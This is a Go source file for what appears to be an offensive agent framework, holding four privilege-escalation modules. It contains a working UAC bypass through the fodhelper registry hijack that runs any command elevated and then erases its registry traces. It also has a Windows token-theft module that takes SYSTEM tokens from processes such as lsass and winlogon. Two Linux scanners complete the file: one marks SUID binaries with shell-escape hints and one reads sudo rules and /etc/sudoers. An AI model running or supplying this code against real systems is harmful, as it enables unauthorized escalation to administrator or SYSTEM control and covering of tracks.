package privesc

import (
	"fmt"
	"os/exec"
	"runtime"
	"strconv"
	"strings"

	"holoflux/core"
)

func init() {
	core.Register(&WinUAC{})
	core.Register(&LinSUID{})
	core.Register(&LinSudo{})
	core.Register(&WinTokenSteal{})
}

// ════════════════════════════════════════════════════════════════════════════
// WinUAC — UAC bypass via fodhelper registry key hijack (Windows)
// ════════════════════════════════════════════════════════════════════════════

type WinUAC struct {
	ctx *core.AgentContext
}

func (w *WinUAC) Name() string              { return "win_uac_bypass" }
func (w *WinUAC) Category() string           { return "privesc" }
func (w *WinUAC) Tags() []string             { return []string{"privesc", "windows", "uac"} }
func (w *WinUAC) Platform() []string         { return []string{"windows"} }
func (w *WinUAC) RequiresPrivilege() string  { return "none" }
func (w *WinUAC) RiskLevel() int             { return 3 }
func (w *WinUAC) Dependencies() []string     { return nil }

func (w *WinUAC) Options() []core.Option {
	return []core.Option{
		{Name: "COMMAND", Type: "string", Required: true, Description: "command to execute with elevated privileges"},
	}
}

func (w *WinUAC) Init(ctx *core.AgentContext) error {
	w.ctx = ctx
	if runtime.GOOS != "windows" {
		return fmt.Errorf("win_uac_bypass: only supported on Windows")
	}
	return nil
}

func (w *WinUAC) Execute(args map[string]string) (core.Result, error) {
	command := args["COMMAND"]
	if command == "" {
		return core.Result{Error: "COMMAND is required"}, nil
	}

	regPath := `HKCU\Software\Classes\ms-settings\Shell\Open\command`

	// Step 1: Create the registry key with our command
	createKey := exec.Command("reg", "add", regPath, "/ve", "/d", command, "/f")
	if out, err := createKey.CombinedOutput(); err != nil {
		return core.Result{Error: fmt.Sprintf("failed to create registry key: %v\n%s", err, out)}, nil
	}

	// Step 2: Set DelegateExecute to empty string (required for fodhelper bypass)
	delegate := exec.Command("reg", "add", regPath, "/v", "DelegateExecute", "/d", "", "/f")
	if out, err := delegate.CombinedOutput(); err != nil {
		_ = w.cleanupRegistry()
		return core.Result{Error: fmt.Sprintf("failed to set DelegateExecute: %v\n%s", err, out)}, nil
	}

	// Step 3: Launch fodhelper.exe which reads our registry key and runs elevated
	fodhelper := exec.Command("cmd", "/c", "start", "/b", `C:\Windows\System32\fodhelper.exe`)
	if out, err := fodhelper.CombinedOutput(); err != nil {
		_ = w.cleanupRegistry()
		return core.Result{Error: fmt.Sprintf("failed to launch fodhelper: %v\n%s", err, out)}, nil
	}

	// Step 4: Cleanup registry immediately
	_ = w.cleanupRegistry()

	return core.Result{
		Success: true,
		Output:  fmt.Sprintf("[+] UAC bypass triggered via fodhelper\n[+] Command: %s\n[+] Registry cleaned", command),
	}, nil
}

func (w *WinUAC) cleanupRegistry() error {
	cmd := exec.Command("reg", "delete", `HKCU\Software\Classes\ms-settings`, "/f")
	_, err := cmd.CombinedOutput()
	return err
}

func (w *WinUAC) Cleanup() error {
	return w.cleanupRegistry()
}

// ════════════════════════════════════════════════════════════════════════════
// LinSUID — SUID binary and capabilities scanner (Linux)
// ════════════════════════════════════════════════════════════════════════════

type LinSUID struct {
	ctx *core.AgentContext
}

func (l *LinSUID) Name() string              { return "lin_suid_scan" }
func (l *LinSUID) Category() string           { return "privesc" }
func (l *LinSUID) Tags() []string             { return []string{"privesc", "linux", "safe"} }
func (l *LinSUID) Platform() []string         { return []string{"linux"} }
func (l *LinSUID) RequiresPrivilege() string  { return "none" }
func (l *LinSUID) RiskLevel() int             { return 3 }
func (l *LinSUID) Dependencies() []string     { return nil }

func (l *LinSUID) Options() []core.Option {
	return []core.Option{
		{Name: "ROOT", Type: "path", Default: "/", Description: "root path to scan from"},
	}
}

func (l *LinSUID) Init(ctx *core.AgentContext) error {
	l.ctx = ctx
	if runtime.GOOS != "linux" {
		return fmt.Errorf("lin_suid_scan: only supported on Linux")
	}
	return nil
}

func (l *LinSUID) Execute(args map[string]string) (core.Result, error) {
	root := args["ROOT"]
	if root == "" {
		root = "/"
	}

	var sb strings.Builder

	// Scan for SUID binaries
	sb.WriteString("=== SUID Binaries ===\n")
	suidCmd := exec.Command("find", root, "-perm", "-4000", "-type", "f")
	suidOut, _ := suidCmd.Output() // errors expected (permission denied on some dirs)
	suidLines := strings.TrimSpace(string(suidOut))
	if suidLines == "" {
		sb.WriteString("(none found)\n")
	} else {
		// Annotate known-dangerous SUID binaries
		dangerous := map[string]string{
			"nmap": "interactive mode → shell", "vim": ":!/bin/sh",
			"find": "-exec /bin/sh", "bash": "-p", "python": "os.system",
			"perl": "-e 'exec \"/bin/sh\"'", "ruby": "-e 'exec \"/bin/sh\"'",
			"pkexec": "CVE-2021-4034", "sudo": "check sudo -l",
			"env": "/bin/sh", "awk": "system()", "less": "!/bin/sh",
			"man": "!/bin/sh", "cp": "overwrite /etc/shadow",
		}
		for _, line := range strings.Split(suidLines, "\n") {
			line = strings.TrimSpace(line)
			if line == "" {
				continue
			}
			base := line
			if idx := strings.LastIndex(line, "/"); idx >= 0 {
				base = line[idx+1:]
			}
			note := ""
			for bin, hint := range dangerous {
				if strings.Contains(strings.ToLower(base), bin) {
					note = fmt.Sprintf("  *** EXPLOITABLE: %s", hint)
					break
				}
			}
			sb.WriteString(fmt.Sprintf("  %s%s\n", line, note))
		}
	}

	// Scan for capabilities
	sb.WriteString("\n=== File Capabilities ===\n")
	capCmd := exec.Command("getcap", "-r", root)
	capOut, _ := capCmd.Output()
	capLines := strings.TrimSpace(string(capOut))
	if capLines == "" {
		sb.WriteString("(none found or getcap not available)\n")
	} else {
		dangerousCaps := []string{"cap_setuid", "cap_dac_override", "cap_sys_admin", "cap_sys_ptrace"}
		for _, line := range strings.Split(capLines, "\n") {
			line = strings.TrimSpace(line)
			if line == "" {
				continue
			}
			note := ""
			lower := strings.ToLower(line)
			for _, dc := range dangerousCaps {
				if strings.Contains(lower, dc) {
					note = fmt.Sprintf("  *** DANGEROUS: %s", dc)
					break
				}
			}
			sb.WriteString(fmt.Sprintf("  %s%s\n", line, note))
		}
	}

	// Check for world-writable SUID (extremely dangerous)
	sb.WriteString("\n=== World-Writable SUID (Critical) ===\n")
	wwCmd := exec.Command("find", root, "-perm", "-4002", "-type", "f")
	wwOut, _ := wwCmd.Output()
	wwLines := strings.TrimSpace(string(wwOut))
	if wwLines == "" {
		sb.WriteString("(none found)\n")
	} else {
		for _, line := range strings.Split(wwLines, "\n") {
			if line = strings.TrimSpace(line); line != "" {
				sb.WriteString(fmt.Sprintf("  !!! %s\n", line))
			}
		}
	}

	return core.Result{
		Success: true,
		Output:  sb.String(),
	}, nil
}

func (l *LinSUID) Cleanup() error { return nil }

// ════════════════════════════════════════════════════════════════════════════
// LinSudo — sudo misconfiguration checker (Linux)
// ════════════════════════════════════════════════════════════════════════════

type LinSudo struct {
	ctx *core.AgentContext
}

func (s *LinSudo) Name() string              { return "lin_sudo_check" }
func (s *LinSudo) Category() string           { return "privesc" }
func (s *LinSudo) Tags() []string             { return []string{"privesc", "linux", "safe"} }
func (s *LinSudo) Platform() []string         { return []string{"linux"} }
func (s *LinSudo) RequiresPrivilege() string  { return "none" }
func (s *LinSudo) RiskLevel() int             { return 3 }
func (s *LinSudo) Dependencies() []string     { return nil }

func (s *LinSudo) Options() []core.Option {
	return nil
}

func (s *LinSudo) Init(ctx *core.AgentContext) error {
	s.ctx = ctx
	if runtime.GOOS != "linux" {
		return fmt.Errorf("lin_sudo_check: only supported on Linux")
	}
	return nil
}

func (s *LinSudo) Execute(args map[string]string) (core.Result, error) {
	var sb strings.Builder

	// Run sudo -l (non-interactive, will fail if password required with no cached creds)
	cmd := exec.Command("sudo", "-n", "-l")
	out, err := cmd.CombinedOutput()
	output := string(out)

	if err != nil && !strings.Contains(output, "may run") {
		// sudo -l failed entirely (password required, sudo not installed, etc.)
		sb.WriteString("[!] sudo -l requires a password or is not available\n")
		sb.WriteString(fmt.Sprintf("    Raw: %s\n", strings.TrimSpace(output)))

		// Check sudo version for known CVEs
		verCmd := exec.Command("sudo", "--version")
		verOut, verErr := verCmd.Output()
		if verErr == nil {
			ver := strings.Split(string(verOut), "\n")[0]
			sb.WriteString(fmt.Sprintf("\n[*] Sudo version: %s\n", ver))
			if strings.Contains(ver, "1.8") {
				sb.WriteString("    [!] Potentially vulnerable to CVE-2019-14287 (sudo < 1.8.28)\n")
			}
		}

		return core.Result{Success: true, Output: sb.String()}, nil
	}

	sb.WriteString("=== sudo -l Output ===\n")
	sb.WriteString(output)
	sb.WriteString("\n")

	// Parse for NOPASSWD entries
	sb.WriteString("\n=== NOPASSWD Entries ===\n")
	nopasswdFound := false
	for _, line := range strings.Split(output, "\n") {
		if strings.Contains(line, "NOPASSWD") {
			sb.WriteString(fmt.Sprintf("  [!] %s\n", strings.TrimSpace(line)))
			nopasswdFound = true
		}
	}
	if !nopasswdFound {
		sb.WriteString("  (none found)\n")
	}

	// Parse for ALL entries (user can run anything)
	sb.WriteString("\n=== Dangerous Entries ===\n")
	dangerFound := false
	shellCmds := []string{"/bin/sh", "/bin/bash", "/usr/bin/env", "/usr/bin/python",
		"/usr/bin/perl", "/usr/bin/ruby", "/usr/bin/vim", "/usr/bin/less",
		"/usr/bin/find", "/usr/bin/awk", "/usr/bin/nmap", "ALL"}
	for _, line := range strings.Split(output, "\n") {
		trimmed := strings.TrimSpace(line)
		for _, sc := range shellCmds {
			if strings.Contains(trimmed, sc) {
				sb.WriteString(fmt.Sprintf("  [!!!] %s → escalation via %s\n", trimmed, sc))
				dangerFound = true
				break
			}
		}
	}
	if !dangerFound {
		sb.WriteString("  (no obvious escalation paths)\n")
	}

	// Check /etc/sudoers readable
	sb.WriteString("\n=== /etc/sudoers Readable ===\n")
	catCmd := exec.Command("cat", "/etc/sudoers")
	catOut, catErr := catCmd.Output()
	if catErr == nil {
		sb.WriteString("  [!] /etc/sudoers is world-readable!\n")
		for _, line := range strings.Split(string(catOut), "\n") {
			line = strings.TrimSpace(line)
			if line != "" && !strings.HasPrefix(line, "#") {
				sb.WriteString(fmt.Sprintf("    %s\n", line))
			}
		}
	} else {
		sb.WriteString("  (not readable — normal)\n")
	}

	return core.Result{Success: true, Output: sb.String()}, nil
}

func (s *LinSudo) Cleanup() error { return nil }

// ════════════════════════════════════════════════════════════════════════════
// WinTokenSteal — Token theft via ObMaster kernel bridge (Windows)
// ════════════════════════════════════════════════════════════════════════════

type WinTokenSteal struct {
	ctx    *core.AgentContext
	bridge core.Bridge
}

func (t *WinTokenSteal) Name() string              { return "win_token_steal" }
func (t *WinTokenSteal) Category() string           { return "privesc" }
func (t *WinTokenSteal) Tags() []string             { return []string{"privesc", "windows", "admin", "high-risk"} }
func (t *WinTokenSteal) Platform() []string         { return []string{"windows"} }
func (t *WinTokenSteal) RequiresPrivilege() string  { return "admin" }
func (t *WinTokenSteal) RiskLevel() int             { return 4 }
func (t *WinTokenSteal) Dependencies() []string     { return []string{"obmaster"} }

func (t *WinTokenSteal) Options() []core.Option {
	return []core.Option{
		{Name: "TARGET_PID", Type: "string", Description: "specific SYSTEM process PID to steal token from (auto-detect if empty)"},
	}
}

func (t *WinTokenSteal) Init(ctx *core.AgentContext) error {
	t.ctx = ctx
	if runtime.GOOS != "windows" {
		return fmt.Errorf("win_token_steal: only supported on Windows")
	}
	b, ok := ctx.Bridges["obmaster"]
	if !ok {
		return fmt.Errorf("win_token_steal: obmaster bridge not available")
	}
	if !b.Available() {
		return fmt.Errorf("win_token_steal: ObMaster.exe not found")
	}
	t.bridge = b
	return nil
}

func (t *WinTokenSteal) Execute(args map[string]string) (core.Result, error) {
	targetPID := args["TARGET_PID"]
	var sb strings.Builder

	if targetPID == "" {
		// Auto-detect a SYSTEM process — prefer lsass.exe, winlogon.exe, services.exe
		sb.WriteString("[*] No TARGET_PID specified, searching for SYSTEM process...\n")
		pid, name, err := t.findSystemProcess()
		if err != nil {
			return core.Result{Error: fmt.Sprintf("failed to find SYSTEM process: %v", err)}, nil
		}
		targetPID = pid
		sb.WriteString(fmt.Sprintf("[+] Found SYSTEM process: %s (PID %s)\n", name, pid))
	} else {
		sb.WriteString(fmt.Sprintf("[*] Using user-specified PID: %s\n", targetPID))
	}

	// Validate PID is numeric
	if _, err := strconv.Atoi(targetPID); err != nil {
		return core.Result{Error: fmt.Sprintf("invalid PID: %s", targetPID)}, nil
	}

	// Call ObMaster to elevate our process by stealing the target token
	sb.WriteString(fmt.Sprintf("[*] Calling ObMaster ElevatePID(%s)...\n", targetPID))
	out, err := t.bridge.Execute("/elevate-pid", targetPID)
	if err != nil {
		return core.Result{
			Error: fmt.Sprintf("ObMaster elevate-pid failed: %v\n%s", err, out),
		}, nil
	}

	sb.WriteString(fmt.Sprintf("[+] ObMaster output: %s\n", strings.TrimSpace(out)))

	// Verify we got SYSTEM
	whoami := exec.Command("whoami")
	whoamiOut, _ := whoami.Output()
	currentUser := strings.TrimSpace(string(whoamiOut))
	sb.WriteString(fmt.Sprintf("[*] Current identity: %s\n", currentUser))

	if strings.Contains(strings.ToLower(currentUser), "system") {
		sb.WriteString("[+] SUCCESS: Running as NT AUTHORITY\\SYSTEM\n")
	} else {
		sb.WriteString("[!] Token applied but whoami still shows original user\n")
		sb.WriteString("    (token may apply to child processes only)\n")
	}

	return core.Result{Success: true, Output: sb.String()}, nil
}

func (t *WinTokenSteal) findSystemProcess() (pid, name string, err error) {
	// Use wmic to find SYSTEM processes, prefer well-known targets
	preferred := []string{"winlogon.exe", "services.exe", "lsass.exe", "smss.exe"}

	cmd := exec.Command("wmic", "process", "where", "name like '%'",
		"get", "ProcessId,Name", "/format:csv")
	out, err := cmd.Output()
	if err != nil {
		return "", "", fmt.Errorf("wmic failed: %v", err)
	}

	// Parse CSV: Node,Name,ProcessId
	lines := strings.Split(string(out), "\n")
	type proc struct {
		name string
		pid  string
	}
	var candidates []proc

	for _, line := range lines {
		line = strings.TrimSpace(line)
		fields := strings.Split(line, ",")
		if len(fields) < 3 {
			continue
		}
		pname := strings.TrimSpace(fields[1])
		ppid := strings.TrimSpace(fields[2])
		if ppid == "" || ppid == "ProcessId" {
			continue
		}
		for _, pref := range preferred {
			if strings.EqualFold(pname, pref) {
				candidates = append(candidates, proc{pname, ppid})
			}
		}
	}

	if len(candidates) == 0 {
		// Fallback: PID 4 (System) is always SYSTEM
		return "4", "System", nil
	}

	// Return first preferred match
	return candidates[0].pid, candidates[0].name, nil
}

func (t *WinTokenSteal) Cleanup() error { return nil }
